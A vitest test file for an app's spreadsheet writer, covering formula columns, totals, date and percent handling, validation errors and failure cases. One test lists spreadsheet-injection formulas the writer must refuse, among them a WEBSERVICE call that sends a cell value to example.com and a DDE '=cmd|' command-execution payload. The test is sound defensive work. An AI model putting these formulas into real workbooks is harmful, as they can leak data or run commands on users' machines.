import { existsSync } from 'node:fs'
import { writeFile } from 'node:fs/promises'
import { join } from 'node:path'
import { describe, expect, it } from 'vitest'
import { xlsxSidecarPath } from '../../../packages/cli/src/resources'
import { createWorkbookWriter } from '../src/main/projects/work/writers/workbook'
import { dateSerial, readSheet } from '../src/main/projects/work/writers/workbook-sheet'
import {
  caller,
  commandDeps,
  realCommand,
  scriptedCommand,
  type Answer,
  type CommandCall,
} from './work-command-double'

const food = {
  name: '간식',
  columns: [
    { title: '품목', kind: 'text' },
    { title: '단가', kind: 'amount' },
    { title: '수량', kind: 'integer' },
    { title: '금액', kind: 'amount', formula: '=[단가]*[수량]' },
  ],
  rows: [
    ['생수', 450, 400, null],
    ['다과', '3,200', 300, null],
  ],
  total: { label: '합계', columns: ['금액'] },
}
const sheet = (columns: unknown[], rows: unknown[], more: Record<string, unknown> = {}) => ({
  name: '표',
  columns,
  rows,
  ...more,
})

function setup(answer: (call: CommandCall) => Answer | Promise<Answer> = () => undefined) {
  const command = scriptedCommand(answer)
  const { deps, folders } = commandDeps(command.cli)
  const writer = createWorkbookWriter(deps)
  const send = caller(writer)
  return {
    ...command,
    deps,
    folders,
    writer,
    write: (sheets: unknown, more?: boolean, signal?: AbortSignal) =>
      send('write_workbook', { sheets, ...(more === undefined ? {} : { more }) }, signal),
  }
}

/** The table the command got for the first sheet */
const rowsOf = (call: CommandCall | undefined) =>
  (call?.input as { sheets: { rows: unknown[][] }[] }).sheets[0]!.rows
const looksOf = (calls: CommandCall[]) =>
  calls.find((c) => c.args[1] === 'apply')!.input as Record<string, unknown>[]

describe('what the model sends becomes cells', () => {
  it('fills a formula column, adds up the total and keeps the header first', async () => {
    const { write, calls, writer } = setup()
    expect((await write([food])).isError).toBeFalsy()
    expect(rowsOf(calls[0])).toEqual([
      ['품목', '단가', '수량', '금액'],
      ['생수', 450, 400, '=B2*C2'],
      ['다과', 3200, 300, '=B3*C3'],
      ['합계', null, null, '=SUM($D$2:$D$3)'],
    ])
    expect(writer.made?.format).toBe('xlsx')
    expect(writer.made?.bytes.length).toBeGreaterThan(0)
  })

  it('reads another sheet by its names, also one that comes later', async () => {
    const { write, calls } = setup()
    const total = {
      name: '총괄',
      columns: [
        { title: '구분', kind: 'text' },
        { title: '예산', kind: 'amount' },
      ],
      rows: [['간식', "=SUM([간식's!금액])"]],
    }
    await write([total], true)
    await write([{ ...food, name: "간식's" }])
    expect(rowsOf(calls[0])[1]).toEqual(['간식', "=SUM('간식''s'!$D$2:$D$3)"])
  })

  it('turns days into real dates and percents into fractions', async () => {
    const { write, calls } = setup()
    await write([
      sheet(
        [
          { title: '날', kind: 'date' },
          { title: '비율', kind: 'percent' },
        ],
        [
          ['2026-10-09', '12.5%'],
          ['2026.3.2', 0],
        ],
      ),
    ])
    expect(rowsOf(calls[0]).slice(1)).toEqual([
      [46304, 0.125],
      [46083, 0],
    ])
    const formats = looksOf(calls).flatMap((op) => {
      const { numberFormat } = (op.format ?? {}) as { numberFormat?: string }
      return numberFormat ? [[op.range, numberFormat]] : []
    })
    expect(formats).toEqual([
      ['A2:A3', 'yyyy-mm-dd'],
      ['B2:B3', '0.0%'],
    ])
    expect(dateSerial('2026-02-30')).toBeNull()
  })

  it('leaves blanks open, and what is computed from them', async () => {
    const { write, calls } = setup()
    await write([
      { ...food, rows: [['보험', '○○○', 1, null], [], ['생수', 450, 400, null]], total: undefined },
    ])
    expect(rowsOf(calls[0]).slice(1)).toEqual([
      ['보험', '○○○', 1, '○○○'],
      // an empty row stays a row, so that no address moves, and computes nothing
      [null, null, null, null],
      ['생수', 450, 400, '=B4*C4'],
    ])
  })

  it('totals a ratio from the totals', async () => {
    const { write, calls } = setup()
    const columns = [
      { title: '구분', kind: 'text' },
      { title: '예산', kind: 'amount' },
      { title: '집행', kind: 'amount' },
      { title: '집행률', kind: 'percent', formula: '=[집행]/[예산]' },
    ]
    const rows = [['가', 100, 50, null]]
    const refused = await write([
      sheet(columns, rows, { total: { label: '계', columns: ['집행률'] } }),
    ])
    expect(refused.output).toContain('add that column to "total" too')
    await write([
      sheet(columns, rows, { total: { label: '계', columns: ['예산', '집행', '집행률'] } }),
    ])
    expect(rowsOf(calls[0]).at(-1)).toEqual(['계', '=SUM($B$2:$B$2)', '=SUM($C$2:$C$2)', '=C3/B3'])
  })

  it('gives every sheet the look of the app', async () => {
    const { write, calls } = setup()
    await write([food])
    const looks = looksOf(calls)
    expect(looks).toContainEqual({
      op: 'format_range',
      sheet: '간식',
      range: 'A1:D1',
      format: expect.objectContaining({ bold: true, fillColor: '#EDEDED' }),
    })
    expect(looks).toContainEqual({
      op: 'format_range',
      sheet: '간식',
      range: 'A4:D4',
      format: { bold: true, border: expect.objectContaining({ type: 'top' }) },
    })
    expect(looks).toContainEqual({ op: 'set_freeze', sheet: '간식', rows: 1, columns: 0 })
    expect(looks).toContainEqual(
      expect.objectContaining({
        op: 'set_page_setup',
        paperSize: 9,
        fitToWidth: 1,
        fitToHeight: 0,
      }),
    )
    expect(looks.filter((op) => op.op === 'set_col_width')).toHaveLength(4)
  })
})

describe('what cannot be right goes back with its place', () => {
  const problemsOf = (raw: unknown) => readSheet(raw).problems.join('\n')
  const one = (kind: string, value: unknown) =>
    problemsOf(sheet([{ title: '값', kind }], [[value]]))

  it.each([
    ['date', '2026-13-01', 'YYYY-MM-DD'],
    ['date', 46304, 'YYYY-MM-DD'],
    ['percent', 25, '"25%"'],
    ['percent', 0.25, '"25%"'],
    ['amount', '약 30만원', 'is not a number'],
    ['integer', '3명', 'is not a number'],
    ['text', '=A1', 'the kind of its result'],
    ['amount', { value: 1, kind: 'money' }, 'kind is one of'],
    ['amount', [1], 'a cell is'],
  ])('%s %j', (kind, value, reason) => {
    expect(one(kind, value)).toContain(`row 1, "값": `)
    expect(one(kind, value)).toContain(reason)
  })

  it.each([
    ['1월/2월', 'cannot hold /'],
    ['가[나]', 'cannot hold [ ]'],
    ['', 'needs a "name"'],
    ['가'.repeat(32), 'at most 31'],
    ['History', 'choose another'],
  ])('a sheet called %j', (name, reason) => {
    expect(problemsOf({ ...food, name })).toContain(reason)
  })

  it('cleans what needs no question', () => {
    expect(readSheet({ ...food, name: " '간식\u0007  비' " }).sheet.name).toBe('간식 비')
  })

  it('keeps to the limits', () => {
    const column = { title: '값', kind: 'integer' }
    expect(problemsOf(sheet([column], Array(2001).fill([1])))).toContain('at most 2000 rows')
    expect(problemsOf(sheet([column], [[1, 2]]))).toContain('2 cells for 1 columns')
    const many = Array.from({ length: 41 }, (_, i) => ({ title: `열${i}`, kind: 'text' }))
    expect(problemsOf(sheet(many, []))).toContain('at most 40 columns')
    expect(problemsOf(sheet([column, column], []))).toContain('two columns are called "값"')
  })

  it('keeps the good sheets, so that only the others come again', async () => {
    const { write, calls, writer } = setup()
    const bad = { ...food, name: '나쁜/이름' }
    const result = await write([food, bad])
    expect(result.isError).toBe(true)
    expect(result.output).toContain('Kept so far: "간식"')
    expect(calls).toHaveLength(0)
    await write([{ ...bad, name: '교통' }])
    expect((calls[0]!.input as { sheets: { name: string }[] }).sheets.map((s) => s.name)).toEqual([
      '간식',
      '교통',
    ])
    expect(writer.made).not.toBeNull()
  })
})

describe('a sum over one cell', () => {
  const share = (formula: string) =>
    sheet(
      [
        { title: '금액', kind: 'amount' },
        { title: '비율', kind: 'percent', formula },
      ],
      [
        [30, null],
        [70, null],
      ],
    )

  it('goes back: every share would read 100%', async () => {
    const { write, calls } = setup()
    const result = await write([share('=[금액]/SUM( [금액] )')])
    expect(result.isError).toBe(true)
    expect(result.output).toContain('write [표!Title]')
    expect(calls).toHaveLength(0)
  })

  it('is fine over the column, over several cells and in a text', async () => {
    const { write, writer } = setup()
    await write([share('=IF([금액]>0,[금액]/SUM([표!금액]),MAX([금액],"SUM([금액])"))')])
    expect(writer.made).not.toBeNull()
  })
})

describe('formulas stay inside the workbook', () => {
  it.each([
    '=WEBSERVICE("https://example.com/?q="&A2)',
    '=_xlfn.WEBSERVICE("https://example.com")',
    '=IF(1,hyperlink ("https://example.com","x"),0)',
    '=IMAGE("https://example.com/a.png")',
    '=INDIRECT("\'https://example.com/x\'#$Sheet1.A1")',
    "=cmd|'/c calc'!A0",
    "='C:\\Users\\me\\[Book.xlsx]Sheet1'!A1",
    "='https://example.com/[b.xlsx]S'!A1",
    '=[Book.xlsx]Sheet1!A1',
    '=[1]Sheet1!A1',
    '=IMPORTXML("https://example.com","//a")',
    '=RTD("a",,"b")',
  ])('refuses %s', async (formula) => {
    const { write, calls } = setup()
    const result = await write([sheet([{ title: '값', kind: 'amount' }], [[formula]])])
    expect(result.isError).toBe(true)
    expect(result.output).toContain('"표", row 1, "값"')
    expect(calls).toHaveLength(0)
  })

  it('leaves texts inside a formula alone', async () => {
    const { write, calls } = setup()
    const formula = '=IF(A2>1,"[값] IMAGE(x) | \'a\'","""")'
    await write([
      sheet(
        [
          { title: '값', kind: 'integer' },
          { title: '글', kind: 'text' },
        ],
        [[1, { value: formula, kind: 'text' }]],
      ),
    ])
    expect(rowsOf(calls[0])[1]![1]).toBe(formula)
  })

  it('names the first cause of an error, not what follows from it', async () => {
    const { write, writer } = setup(({ args }) =>
      args[1] === 'recalc'
        ? { errors: { '#NAME?': ['간식!D2', '간식!D4'] }, uncomputed: [] }
        : undefined,
    )
    const { output, isError } = await write([food])
    expect(isError).toBe(true)
    expect(output).toContain('"간식", row 1, "금액" (간식!D2): #NAME? from =[단가]*[수량]')
    expect(output).not.toContain('D4')
    expect(writer.made).toBeNull()
  })
})

describe('the command fails', () => {
  it('says why without a path of this PC, and the sheets are still there', async () => {
    let broken = true
    const { write, folders, writer } = setup(({ args }) =>
      broken ? { error: `${args[4]}: sheets[0].name is bad` } : undefined,
    )
    const { output, isError } = await write([food])
    expect(isError).toBe(true)
    expect(output).toContain('table.json: sheets[0].name is bad')
    expect(output).not.toContain(folders[0]!)
    expect(existsSync(folders[0]!)).toBe(false)
    broken = false
    await write([])
    expect(writer.made).not.toBeNull()
  })

  it('says nothing of a crash or a timeout but that it happened', async () => {
    const { write, writer } = setup(() => 'crash')
    const { output } = await write([food])
    expect(output).toContain('the app could not run the conversion')
    expect(output).not.toMatch(/timed out|work-writer/)
    expect(writer.made).toBeNull()
  })

  it('is stopped with the run and starts nothing after it', async () => {
    const stop = new AbortController()
    const { write, calls, writer } = setup(({ signal }) => {
      expect(signal).toBe(stop.signal)
      stop.abort()
      return undefined
    })
    await expect(write([food], false, stop.signal)).rejects.toThrow()
    expect(calls).toHaveLength(1)
    expect(writer.made).toBeNull()
  })
})

describe('a workbook that was stopped goes on', () => {
  it('from the kept sheets', async () => {
    const first = setup()
    await first.write([food], true)
    const draft = JSON.parse(JSON.stringify(first.writer.draft()))
    const again = setup()
    const writer = createWorkbookWriter(again.deps, draft)
    expect(writer.prompt).toContain('Sheets already written and kept: "간식"')
    await caller(writer)('write_workbook', { sheets: [] })
    expect(rowsOf(again.calls[0])).toHaveLength(4)
    expect(writer.made).not.toBeNull()
  })

  it.each([null, 'text', { sheets: 'x' }, { sheets: [{ name: 3 }, null] }, { pages: [] }])(
    'and ignores a draft that is none: %j',
    (draft) => {
      const writer = createWorkbookWriter(setup().deps, draft)
      expect(writer.draft()).toEqual({ sheets: [] })
      expect(writer.prompt).not.toContain('stopped before')
    },
  )
})

// a checkout without the Rust build has no workbook engine
describe.skipIf(!xlsxSidecarPath())('the real command', () => {
  it('makes three sheets that open with their values and formats', async () => {
    const cli = realCommand()
    const { deps } = commandDeps(cli)
    const writer = createWorkbookWriter(deps)
    const write = (sheets: unknown[]) => caller(writer)('write_workbook', { sheets })
    const summary = (name: string) => ({
      name: '총괄',
      columns: [
        { title: '구분', kind: 'text' },
        { title: '예산', kind: 'amount' },
        { title: '비율', kind: 'percent', formula: '=[예산]/SUM([총괄!예산])' },
      ],
      rows: [
        ['간식', `=${name}([간식!금액])`],
        ['교통', '=SUM([교통!금액])'],
      ],
      total: { label: '합계', columns: ['예산', '비율'] },
    })
    const travel = {
      name: '교통',
      columns: [
        { title: '날짜', kind: 'date' },
        { title: '금액', kind: 'amount' },
      ],
      rows: [['2026-10-09', 260000]],
    }
    const wrong = await write([summary('SUMM'), food, travel])
    expect(wrong.output).toContain('"총괄", row 1, "예산" (총괄!B2): #NAME?')
    expect(wrong.output.match(/^- /gm)).toHaveLength(1)
    expect((await write([summary('SUM')])).output).toContain('is made')

    await deps.withTempDir(async (dir) => {
      const file = join(dir, 'book.xlsx')
      await writeFile(file, writer.made!.bytes)
      const read = async (name: string) =>
        (await cli.run(['sheet', 'read', file, '--sheet', name, '--formats'])).json!
          .detail as unknown as {
          rows: unknown[][]
          formats: Record<string, Record<string, unknown>>
          features: { frozen: unknown }
        }
      const total = await read('총괄')
      expect(total.rows).toEqual([
        ['구분', '예산', '비율'],
        ['간식', 1140000, expect.closeTo(0.814, 3)],
        ['교통', 260000, expect.closeTo(0.186, 3)],
        ['합계', 1400000, 1],
      ])
      expect(total.formats.B2).toMatchObject({ numberFormat: '#,##0' })
      expect(total.formats.A1).toMatchObject({ bold: true, fillColor: '#EDEDED' })
      expect(total.features.frozen).toEqual({ rows: 1, columns: 0 })
      const trip = await read('교통')
      expect(trip.rows[1]).toEqual([46304, 260000])
      expect(trip.formats.A2).toMatchObject({ numberFormat: 'yyyy-mm-dd' })
    })
  }, 120_000)
})
